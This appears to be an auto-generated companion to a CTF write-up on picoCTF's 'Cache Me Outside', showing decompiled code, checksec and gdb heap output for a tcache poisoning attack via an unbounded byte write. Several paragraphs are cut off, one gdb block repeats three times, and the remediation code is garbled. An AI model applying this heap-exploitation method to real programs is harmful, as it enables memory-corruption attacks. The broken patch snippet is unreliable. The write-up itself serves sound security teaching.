# Cache Me Outside

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BF57D124A940CF0`
> Repository: CUCTF/ctf-writeups
> Original path: picoctf/pwn/cachemeoutside/README.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/picoctf/pwn/cachemeoutside/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** picoCTF
**Difficulty:** 

## Description

This challenge provides a Linux CLI program with an arbitrary write that is exploited by writing into heap metadata. The exploit performs a tcache poisoning to modify the free list and control what pointer malloc returns. Artifacts: chall/heapedit: vulnerable executable program provided by challenge authors chall/Makefile: makefile that shows how the program was compiled chall/libc.so.6: version of the C standard library used to create the executable solve.py: exploit script that performs a tcache poisoning

## Concept

The heapedit program contains e vulnerability in the main function which allows an attacker to write an arbitrary byte to memory within the processe's memory space using an unbounded offset from a base pointer. Specifically, the problematic line lies in local_a0[local_a8] = local_a9 which allows an attacker to write a single byte local_a9 to anywhere in memory using an offset local_a8 from a base pointer local_a0. This offset goes unchecked and can be positive or negative and as large or small as the attacker needs it to be. For this exploit, it allows us to write into the heap and control heap metadata, specifically the tcache. The tcache (thread-cache) is a per-thread free list where recen

## Objective

Reproduce the documented solution for Cache Me Outside and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Context
- Context (command 2)
- Vulnerability
- Exploitation

## Tools

gdb, checksec, objdump, file, ghidra

## Phases

### analysis: Context

The Cache Me Outisde challenge authors provide a domain and port to connect to the challenge. They also provide a copy of the compiled challenge binary (chall/heapedit) and the source code used to produce the Makefile (chall/Makefile) and the version of libc (chall/libc.so.6) used to compile the binary. They did not provide the .c file used to create the executable. Thus, Ghidra was used to examine code for the binary. Note that when running locally, you will need a flag.txt file in the same dir

Documented artifact:
$ chall/heapedit
You may edit one byte in the program.
Address: 1
Value: 1
t help you: this is a random string.

### analysis: Context (command 2)

The Cache Me Outisde challenge authors provide a domain and port to connect to the challenge. They also provide a copy of the compiled challenge binary (chall/heapedit) and the source code used to produce the Makefile (chall/Makefile) and the version of libc (chall/libc.so.6) used to compile the binary. They did not provide the .c file used to create the executable. Thus, Ghidra was used to examine code for the binary. Note that when running locally, you will need a flag.txt file in the same dir

```bash
file chall/heapedit
heapedit: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=6967c296c25feb50c480b4edb5c56c234bb30392, not stripped

checksec chall/heapedit
[*] '/home/aw3515-picoctf/cache/heapedit'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'./'
    Stripped:   No
```

### analysis: Vulnerability

The heapedit program contains e vulnerability in the main function which allows an attacker to write an arbitrary byte to memory within the processe's memory space using an unbounded offset from a base pointer. Specifically, the problematic line lies in local_a0[local_a8] = local_a9 which allows an attacker to write a single byte local_a9 to anywhere in memory using an offset local_a8 from a base pointer local_a0. This offset goes unchecked and can be positive or negative and as large or small a

Documented artifact:
undefined8 main(void)

{
  long in_FS_OFFSET;
  char local_a9;
  int local_a8;
  int local_a4;
  char *local_a0;
  char *local_98;
  FILE *local_90;
  char *local_88;
  void *local_80;
  char local_78 [32];
  char local_58 [72];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  setbuf(stdout,(char *)0x0);
  local_90 = fopen("flag.txt","r");
  fgets(local_58,0x40,local_90);
  builtin_strncpy(local_78,"this is a random string.",0x19);
  local_a0 = (char *)0x0;
  for (local_a4 = 0; local_a4 < 7; local_a4 = local_a4 + 1) {
    local_98 = (char *)malloc(0x80);
    if (local_a0 == (char *)0x0) {
      local_a0 = local_98;
    }
    builtin_strncpy(local_98,"Congrats! Your flag is: ",0x19);
    strcat(local_98,local_58);
  }
  local_88 = (char *)malloc(0x80);
  builtin_strncpy(local_88,"Sorry! This won\'t help you: ",0x1d);
  strcat(local_88,local_78);
  free(local_98);
  free(local_88);
  local_a8 = 0;
  local_a9 = '\0';
  puts("You may edit one byte i

### exploitation: Exploitation

Exploit overview: the exploit uses an arbitrary byte overwrite to perform tcache poisoning, modifying the tcache freelist in order to control the address that malloc will return. From the objdump, we can see the addresses of the two calls to free() in main: From here we continue on to set a breakpoint at the next free and continue: Currently, the tcache bin the chunks that fall into this range looks like this: Note that when using gdb I used the gef extension, which allows for more visuals and c

```bash
objdump -d heapedit

0000000000400807 :
  400807:       55                      push   %rbp
  400808:       48 89 e5                mov    %rsp,%rbp
  40080b:       48 81 ec c0 00 00 00    sub    $0xc0,%rsp
  400812:       89 bd 4c ff ff ff       mov    %edi,-0xb4(%rbp)
  400818:       48 89 b5 40 ff ff ff    mov    %rsi,-0xc0(%rbp)
  40081f:       64 48 8b 04 25 28 00    mov    %fs:0x28,%rax

...

  4009a3:       e8 d8 fc ff ff          call   400680 
  4009a8:       48 8b 45 80             mov    -0x80(%rbp),%rax
  4009ac:       48 89 c7                mov    %rax,%rdi
  4009af:       e8 cc fc ff ff          call   400680 
  4009b4:       c7 85 60 ff ff ff 00    movl   $0x0,-0xa0(%rbp)

...
```

**Expected:** (gdb) b *0x4009a8
Breakpoint 1 at 0x4009a8
(gdb) r
...
[#0] Id 1, Name: "heapedit", stopped 0x4009a8 in main (), reason: BREAKPOINT
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────trace ────
[#0] 0x4009a8 → main()
(gdb) heap bins tcache
────────────────────────────────────────────────────────────── Tcachebins for thread 1 ──────────────────────────────────────────────
Tcachebins[idx=7, size=0x90, count=1] ← Chunk(addr=0x603800, size=0x90, flags=PREV_INUSE)
(gdb) x/s 0x603800 + 0x10
0x603810:     "lag is: "
...
[tcache bin head] --> [chunk @ 0x603890] --> [chunk @ 0x603800]
...
[tcache bin head] --> [chunk @ 0x603800]
...
(gdb) search-pattern 0x603890

[+] Searching '\x90\x38\x60' in memory
[+] In '[heap]'(0x602000-0x623000), permission=rw-
  0x602088 - 0x602094  →   "\x90\x38\x60[...]"

### exploitation: Exploitation (command 2)

Exploit overview: the exploit uses an arbitrary byte overwrite to perform tcache poisoning, modifying the tcache freelist in order to control the address that malloc will return. From the objdump, we can see the addresses of the two calls to free() in main: From here we continue on to set a breakpoint at the next free and continue: Currently, the tcache bin the chunks that fall into this range looks like this: Note that when using gdb I used the gef extension, which allows for more visuals and c

Documented artifact:
(gdb) b *0x4009b4
Breakpoint 2 at 0x4009b4
(gdb) c
(gdb) heap bins tcache
────────────────────────────────────────────────────────────── Tcachebins for thread 1 ──────────────────────────────────────────────
Tcachebins[idx=7, size=0x90, count=2] ←  Chunk(addr=0x603890, size=0x90, flags=PREV_INUSE)  ←  Chunk(addr=0x603800, size=0x90, flags=PREV_INUSE)
(gdb) x/s 0x603890 + 0x10
0x603900:     "t help you: this is a random string."

**Expected:** (gdb) b *0x4009a8
Breakpoint 1 at 0x4009a8
(gdb) r
...
[#0] Id 1, Name: "heapedit", stopped 0x4009a8 in main (), reason: BREAKPOINT
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────trace ────
[#0] 0x4009a8 → main()
(gdb) heap bins tcache
────────────────────────────────────────────────────────────── Tcachebins for thread 1 ──────────────────────────────────────────────
Tcachebins[idx=7, size=0x90, count=1] ← Chunk(addr=0x603800, size=0x90, flags=PREV_INUSE)
(gdb) x/s 0x603800 + 0x10
0x603810:     "lag is: "
...
[tcache bin head] --> [chunk @ 0x603890] --> [chunk @ 0x603800]
...
[tcache bin head] --> [chunk @ 0x603800]
...
(gdb) search-pattern 0x603890

[+] Searching '\x90\x38\x60' in memory
[+] In '[heap]'(0x602000-0x623000), permission=rw-
  0x602088 - 0x602094  →   "\x90\x38\x60[...]"

### exploitation: Exploitation (command 3)

Exploit overview: the exploit uses an arbitrary byte overwrite to perform tcache poisoning, modifying the tcache freelist in order to control the address that malloc will return. From the objdump, we can see the addresses of the two calls to free() in main: From here we continue on to set a breakpoint at the next free and continue: Currently, the tcache bin the chunks that fall into this range looks like this: Note that when using gdb I used the gef extension, which allows for more visuals and c

Documented artifact:
local_a0[local_a8] = local_a9;
local_80 = malloc(0x80);

**Expected:** (gdb) b *0x4009a8
Breakpoint 1 at 0x4009a8
(gdb) r
...
[#0] Id 1, Name: "heapedit", stopped 0x4009a8 in main (), reason: BREAKPOINT
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────trace ────
[#0] 0x4009a8 → main()
(gdb) heap bins tcache
────────────────────────────────────────────────────────────── Tcachebins for thread 1 ──────────────────────────────────────────────
Tcachebins[idx=7, size=0x90, count=1] ← Chunk(addr=0x603800, size=0x90, flags=PREV_INUSE)
(gdb) x/s 0x603800 + 0x10
0x603810:     "lag is: "
...
[tcache bin head] --> [chunk @ 0x603890] --> [chunk @ 0x603800]
...
[tcache bin head] --> [chunk @ 0x603800]
...
(gdb) search-pattern 0x603890

[+] Searching '\x90\x38\x60' in memory
[+] In '[heap]'(0x602000-0x623000), permission=rw-
  0x602088 - 0x602094  →   "\x90\x38\x60[...]"

### analysis: Remediation

To patch the vulnerability, the arbitrary write should be removed by validating user input. Specifically, the program should ensure that local_a8 remains within valid bounds. In this case checking that local_a8 is positvie and within the allocated buffer's size would prevent writes outside the intended memory region. it could look something likes this: Compiling the program with standard exploit mitigations would make the vulnerability more difficult to exploit: PIE would prevent the use of prog

Documented artifact:
local_a8 = 0;
while (local_a8  0x80) {/*bounded check*/
    printf("Address: ");
    __isoc99_scanf(&DAT_00400b48,&local_a8);
}

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `picoctf/pwn/cachemeoutside/README.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/picoctf/pwn/cachemeoutside/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
